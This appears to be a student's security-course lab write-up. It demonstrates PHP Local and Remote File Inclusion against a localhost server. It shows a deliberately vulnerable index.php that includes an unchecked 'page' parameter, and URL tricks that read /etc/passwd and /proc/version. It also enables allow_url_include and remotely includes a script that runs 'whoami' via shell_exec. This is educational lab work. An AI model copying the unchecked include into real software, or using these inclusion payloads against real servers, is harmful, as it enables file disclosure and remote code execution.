# Navigation
* [Overview](#overview)
* [Objectives](#objectives)
* [Completing the lab](#completing-the-lab)
    * [Part 01 - Setting up the web server](#part-01---setting-up-the-web-server)
    * [Part 02 - Exploiting PHP](#part-02---exploiting-php)
    * [Part 03 - RFI](#part-03---rfi)
## Overview
In this lab, we explored Local File Inclusion (LFI) and Remote File Inclusion (RFI) vulnerabilities in PHP web applications. By setting up a simple PHP web server, we demonstrated how attackers can manipulate URLs to access sensitive local files such as /etc/passwd and /proc/version. We then extended the attack by enabling RFI, hosting remote files, and executing commands on the server through a malicious PHP script.
## Objectives
* Display /etc/passwd using LFI vulnerability via URL manipulation
* Use LFI to display Linux version file
* Configure PHP to enable RFI and include remote rfi.html file
* Create and execute rfi.php with command execution via RFI
## Completing the lab
### Part 01 - Setting up the web server

To start the lab I began by creating a web server by running the following commands:

```
# Create folder for the lab:
mkdir file-inclusion
cd file-inclusion
# Create the index.php file
nano index.php
```

I then filled this with the following content:

```
<a href="index.php?page=page1.html"><button>page1</button></a><br/>
<a href="index.php?page=page2.html"><button>page2</button></a><br/>
<a href="index.php?page=page3.html"><button>page3</button></a><br/>
<?php
$page = $_GET['page'];
echo "<div>";
if(isset($page))
{
 
  include("$page");
}
else
{
  echo "<p>select a page</p>";
}
echo "</div>";
?>
```

I then saved and quit, and pulled some placeholder HTML files, and started my server.

```
# Pull HTML files.
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page1.html
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page2.html
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page3.html
# Start PHP server
php -S 127.0.0.1:9000
```

### Part 02 - Exploiting PHP

I then tried to exploit the file that was being served to provide system information from local files. To do so, I navigated to `127.0.0.1:9000`, here I ensured I was able to navigate to my pages. After this, I adjusted my URL to serve the page `/etc/passwd` instead, I took a screenshot for my first deliverable:

<img src="https://github.com/user-attachments/assets/c11ebf24-79d4-479a-8496-ded39af97f57" />

I then adjusted the URL to serve the file `/proc/version` instead, and took a screenshot for my second deliverable:

<img src="https://github.com/user-attachments/assets/5c6bd369-f940-4226-8234-e7790480afb5" />

### Part 03 - RFI

For this next part we created another web server on port 8000. I began by creating a copy of my html file, and creating a copy of the php.ini file.
```
# Create copies for the RFI webserver
cp page1.html rfi.html
cp /etc/php/8.4/cli/php.ini .
# Edit the php.ini file
nano php.ini
```

Here I changed the `allow_url_include` flag to on.

<img  src="https://github.com/user-attachments/assets/0d72e814-9fe1-41c4-9c90-21ff7907af4b" />

After this I ran the following commands to open up two web servers:

```
# Start one server on port 8000
python3 -m http.server 8000

# Open new terminal 
# Start another server on 9000 using the updated php.ini file.
php -S 127.0.0.1:9000 -c php.ini
```

I then navigated to `http://127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.html` to ensure I was able to get served from the second web server. I took a screenshot for my third deliverable:

<img alt="{DC14240C-1973-4E97-8659-6C9E5C439B67}" src="https://github.com/user-attachments/assets/85298f50-ece6-40d5-84ad-9a8ccaf5f415" />

After this I created a new PHP file named `rfi.php` with the following content that would execute a "whoami" command upon loading:

```
<?php
echo "<pre>";
$output = shell_exec('whoami 2>&1');
echo htmlspecialchars($output);
echo "</pre>";
?>
```

I then navigated to `http://127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.php` which executed my command. I took a screenshot for my fourth deliverable:

<img alt="{E9E4B365-DDA5-4B76-92B0-CC750FCF09AD}" src="https://github.com/user-attachments/assets/427484dc-77e0-4a3c-97b2-70b14d2be95e" />

